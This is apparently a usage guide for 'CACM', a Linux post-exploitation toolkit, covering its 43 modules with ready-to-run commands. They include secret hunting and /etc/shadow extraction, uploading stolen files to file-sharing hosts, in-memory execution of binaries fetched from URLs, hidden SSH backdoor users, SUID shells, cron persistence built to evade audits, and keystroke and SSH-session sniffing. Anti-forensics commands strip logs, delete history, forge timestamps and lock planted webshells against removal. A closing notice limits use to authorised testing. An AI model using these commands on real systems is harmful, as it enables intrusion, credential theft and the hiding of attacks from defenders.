# CACM Tool Usage Guide (v2.4)

> Come and catch me · Linux Post-Exploitation / Persistence / Anti-Forensics Toolkit  
> This guide covers all **43** command modules in v2.4. See the [Reference Table](./CACM-工具速查表---CACM-Tools-Reference-Table) for a one-page summary.

## Table of Contents

- [Quick Start](#quick-start)
- [Global Options](#global-options)
- [Reconnaissance](#-reconnaissance)
- [Network Stealth](#-network-stealth)
- [Remote Access](#-remote-access)
- [Persistence](#-persistence)
- [Privilege Escalation](#-privilege-escalation)
- [Stealth & Anti-Forensics](#-stealth--anti-forensics)
- [Execution](#-execution)
- [Data Collection](#-data-collection)
- [Cryptography](#-cryptography)
- [Tool Fetcher](#-tool-fetcher)
- [Common Aliases](#-common-aliases)
- [v2.4 What's New](#-v24-whats-new)
- [Legal Notice](#-legal-notice)

---

## Quick Start

```bash
# Interactive shell
./CACM

# One-shot command
./CACM -c "scan 10.0.0.0/24 -p 1-65535"

# Disable colors globally (pipe-friendly)
./CACM --no-color -c "searchall /etc"

# List all commands
./CACM -h

# Show help for a specific command
./CACM -c "scan -h"
```

## Global Options

| Option | Description |
|---|---|
| `-c <command>` | Execute one command without entering the interactive shell |
| `-h`, `--help` | Show help |
| `--no-color` | Disable colors globally (new in v2.4) |

---

## 🔍 Reconnaissance

### `scan` — Port scanner & fingerprinting [T1046]
High-performance scanner backed by the gogo engine.
```bash
scan 10.0.0.0/24 -p 1-65535 -t 4000          # full-port, 4000 workers
scan 192.168.1.1 -p top1000 --plugins all    # all plugins
```

### `netspy` — Host discovery (ICMP/ARP/TCP/UDP) [T1018]
```bash
netspy scan 192.168.1.0/24                   # auto-select protocol
netspy scan 10.0.0.0/16 --proto arp
```

### `dns` / `rdns` — DNS & reverse DNS [T1590.005]
```bash
dns google.com github.com                    # concurrent A-record resolution
rdns 8.8.8.8 1.1.1.1                         # via multiple public databases
```

### `sub` / `find_subdomains` — Sub-domain enumeration
```bash
sub example.com                              # via crt.sh / ip.thc
find_subdomains target.com /var/log          # extract from local files
```

### `ws` — Server information collection [T1082]
```bash
ws 10.0.0.1:8080
```

### `xpty` — List PTYs / logged-in users [T1033]
```bash
xpty
```

### `wfind` — Find writable directories [T1083]
```bash
wfind /var/www /home /tmp
```

### `np` — Secret scanner with CN support [T1552.001]
```bash
np /var/www -o leak.txt                      # try |less -R
```

### `searchall` — Filesystem-wide secret hunt [T1552.001]
```bash
searchall / --workers 8 --env                          # whole disk + env vars
searchall /home --suffix .php,.py,.go                  # whitelist suffixes
searchall /home --exclude-ext .log,.bak,.tmp           # exclude (new in v2.4)
searchall /etc --pattern 'API_[A-Z_]+=.*'              # custom regex
```
**v2.4 priority**: `--exclude-ext` blacklist beats `--suffix` / `--extensions` whitelist (consistent with rsync/find/gitignore).

### `lpe` — In-memory linPEAS / winPEAS [T1068]
```bash
lpe --unsafe --timeout=30                    # disk-less
```

### `edr` — EDR / AV / firewall detection [T1518.001]
```bash
edr scan -v -o edr.txt
```

### `jarspy` — Java process & JAR analysis [T1592.002]
```bash
jarspy --list -o /tmp/jars
jarspy --decompile /tmp/jars/app.jar
jarspy heapdump 1234 -o heap.hprof
```

### `xdocker` — Docker container discovery & file extraction [T1613]
```bash
xdocker list
xdocker search password
xdocker copy <id> /etc/shadow ./shadow
```

### `hgrep` — Human-friendly grep [T1083]
```bash
hgrep password /etc /home
```

---

## 🌐 Network Stealth

### `xghostip` — Ghost IP (virtual IP + iptables) [T1090.003]
```bash
GHOST_IP=10.0.0.99 xghostip start
GHOST_NAME=kworker xghostip start
xghostip stop
```

### `xbounce` — TCP port forwarder [T1090.001]
```bash
xbounce 8888 10.0.0.5 22
```

### `portmux` — Port multiplexing with trigger [T1090.001]
```bash
portmux setup 80 1.2.3.4 4444 "X-CMD"
portmux clean
```

### `dl` — Multi-method URL downloader (incl. GitHub proxy) [T1071.001]
```bash
dl https://x.com/f -g -o f                   # -g enables GitHub proxy
dl https://x.com/f --method openssl
```

### `transfer` — Upload to file-sharing services [T1041]
```bash
transfer dump.tar.gz --provider bashupload
transfer /etc --provider 0x0                 # auto-tar directories
```

---

## 🔁 Remote Access

### `xssh` — Stealth SSH (skips known_hosts, ControlMaster reuse) [T1021.004]
```bash
xssh user@host 'id'
xssh -i key.pem user@host
```

### `xscp` — Stealth SCP [T1021.004]
```bash
xscp /tmp/x user@h:/tmp/
```

---

## 🛡️ Persistence

### `xcron` — Cron persistence (systemd timer + crontab dual backend) 🆕 [T1053.003]
New in v2.4. Auto-selects the best backend; supports random time jitter and unit-name disguise.
```bash
xcron add /tmp/.r --random 30m                       # default systemd timer, 30 min jitter
xcron add /tmp/.r --random 30m --bypass-crontab      # systemd only (no crontab footprint)
xcron list
xcron remove 1
xcron remove 1,3,5                                   # batch removal
```

### `ssh_backdoor` — SSH backdoor user lifecycle [T1136.001]
```bash
ssh_backdoor add bk pass123
ssh_backdoor key bk ~/.ssh/id_rsa.pub
ssh_backdoor hide bk                         # hide from who/last
ssh_backdoor protect bk                      # immutable config
ssh_backdoor del bk
```

### `suidshell` — SUID shell backdoor [T1548.001]
```bash
suidshell create --path=/tmp/.s --immutable
suidshell delete --path=/tmp/.s
```

---

## 👤 Privilege Escalation

### `xsu` — Silent user switch (no wtmp/utmp) [T1134.001]
```bash
xsu mysql /bin/bash
xsu redis 'cat /etc/shadow'
```

(`lpe` / `suidshell` covered above.)

---

## 🕵️ Stealth & Anti-Forensics

### `hide` — Hide processes (via /proc bind mount) [T1055]
```bash
hide 1234
hide list
hide unhide 1234
```

### `xhome` — Hidden temporary HOME [T1564.001]
```bash
xhome create --path=/tmp/.h
xhome enter
```

### `xtmux` — Hidden tmux sessions [T1564.001]
```bash
xtmux new -d -s hidden
xtmux attach hidden
```

### `xlock` — Generic file/directory lock (chattr wrapper) 🆕 [T1222.002]
New in v2.4. Anti-IR: even root cannot delete/modify until unlocked.
```bash
xlock /etc/passwd                            # default chattr +i
xlock /var/log --recursive
xlock unlock /etc/passwd
xlock list
```

### `ctime` / `notime` / `notime_cp` — Timestamp manipulation [T1070.006]
```bash
ctime /tmp/a.txt                                     # ctime ← mtime
notime /etc/passwd touch /tmp/a                      # use referenced file's mtime
notime_cp /etc/passwd /tmp/p                         # preserve all timestamps
```

### `shred` — Overwrite & remove [T1070.004]
```bash
shred /tmp/x.log
```

### `xlog` — Log line stripping / journal cleanup [T1070.003]
```bash
xlog "192.168.1.99" /var/log/auth.log
xlog --journal "ssh"
```

### `historydel` — Shell history management [T1070.003]
```bash
historydel list
historydel search 'wget'
historydel delrange 10 20
```

---

## 🧬 Execution

### `memexec` — In-memory binary execution [T1055]
```bash
memexec /tmp/elf arg1 arg2
memexec https://x.com/elf arg                # straight from URL
cat elf | memexec - arg                      # stdin
```

---

## 📡 Data Collection

### `tit` — Sniff process stdin/stdout (keystroke logging) [T1056.001]
```bash
tit 12345 30
```

### `sshmon` — SSH session sniffing [T1040]
```bash
sshmon start --encrypt
sshmon stop
sshmon dump --decrypt
```

---

## 🔐 Cryptography

### `enc` / `dec` — AES-256-GCM encrypt/decrypt [T1027]
Key sourced from `HS_TOKEN` env var.
```bash
HS_TOKEN=mysecret enc plain.txt out.enc
HS_TOKEN=mysecret dec out.enc plain.txt
echo "data" | HS_TOKEN=k enc - -             # stdio
```

---

## 📥 Tool Fetcher

### `bin` — Static binary downloader [T1105]
v2.4 adds `P1soda v0.0.6` (Webshell manager) and `qscan v1.8.1` (asset scanner), all three architectures.
```bash
bin list
bin get qscan                                # auto-detect arch
bin get P1soda --arch linux/arm64
```

---

## 🧰 Common Aliases (`common`)

```bash
ll        # ls -la
lt        # ls -lat (sort by time)
ltr       # ls -latr
lss       # ls -lS (sort by size)
lssr      # ls -lSr
psg X     # ps -ef | grep X | grep -v grep
lsg X     # ls | grep X
```

---

## 🆕 v2.4 What's New

### 1. `xcron` — Cron persistence
- **Dual backend**: auto-selects systemd timer (preferred) or crontab.
- **Random jitter**: `--random 30m` randomises execution time within the window to evade IDS timing.
- **`--bypass-crontab`**: skip the crontab footprint entirely; systemd only — invisible to `crontab -l` audits.
- **Batch management**: `xcron remove 1,3,5` removes by list index.

### 2. `xlock` — File lock
- **chattr wrapper**: default `+i` immutable, can stack `+a` append-only.
- **Recursive**: `--recursive` for whole directories.
- **Whitelist exemption**: trusted files can be marked via xattr to skip locking.
- **Anti-IR**: typical use — lock your webshell/backdoor so even root must `chattr -i` first to remove it.

### 3. `searchall --exclude-ext` — Suffix blacklist
- **Highest priority**: blacklist beats any whitelist (rsync/find/gitignore semantics).
- **Multiple forms**: `--exclude-ext` / `--exclude-extensions` / `-xe`, plus `=value` syntax.
- **Comma-separated**: `.log,.bak,.tmp` or `log,bak,tmp` both accepted.

### 4. `bin` module additions
- **P1soda v0.0.6**: Webshell manager.
- **qscan v1.8.1**: high-performance asset scanner.
- Three architectures: linux/amd64, linux/arm64, windows/amd64.

### 5. `--no-color` global switch
One-flag ANSI shutdown across every command, friendly to `| grep` / `| less` / log redirection.

### 6. SIGINT fix
Ctrl+C no longer leaves stray output or zombie processes; all long-running commands exit gracefully.

---

## ⚠️ Legal Notice

This toolkit is for **authorised** security research and penetration testing **only**. You must obtain written authorisation from the system owner before use, and comply with all applicable laws. The user bears full responsibility for any unauthorised use.
